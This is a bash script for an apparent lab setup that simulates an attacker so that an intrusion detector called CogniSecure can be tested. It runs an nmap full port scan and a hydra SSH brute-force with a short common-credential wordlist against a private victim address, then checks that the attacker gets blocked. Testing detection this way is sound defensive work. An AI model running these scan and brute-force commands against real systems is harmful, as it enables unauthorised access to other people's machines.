#!/usr/bin/env bash
# Runs INSIDE the attacker container. Generates the two attacks CogniSecure should catch:
# a full TCP port scan and an SSH brute-force. Baseline access is shown first (allowed),
# then the attack trips detection and the sensor drops the attacker mid-run.
set -u
VICTIM="${1:-10.20.0.10}"

echo "=== [0] baseline: HTTP to victim should WORK (dev->servers:80 is allowed) ==="
curl -s -m 5 -o /dev/null -w "  HTTP %{http_code} in %{time_total}s\n" "http://$VICTIM/" || echo "  (no baseline — sensor may already be blocking)"

echo; echo "=== [1] nmap full TCP port scan ==="
nmap -Pn -n -sS -T4 -p- --max-retries 1 "$VICTIM"

echo; echo "=== [2] hydra SSH brute-force ==="
printf 'root\nadmin\nlabuser\nubuntu\n'                > /tmp/users.txt
printf 'password\n123456\nadmin\nletmein\npassword123\nqwerty\nroot\ntoor\n12345678\n' > /tmp/pw.txt
hydra -L /tmp/users.txt -P /tmp/pw.txt -t 4 -W 1 -f "ssh://$VICTIM" || true

echo; echo "=== [3] re-test after detection — attacker should now be BLOCKED ==="
echo "  nmap (expect: host seems down / ports filtered):"
nmap -Pn -n -T4 -p22,80 --max-retries 1 "$VICTIM"
echo "  HTTP (expect: timeout):"
curl -s -m 5 -o /dev/null -w "  HTTP %{http_code} in %{time_total}s\n" "http://$VICTIM/" || echo "  HTTP request timed out — DROPPED by CogniSecure"
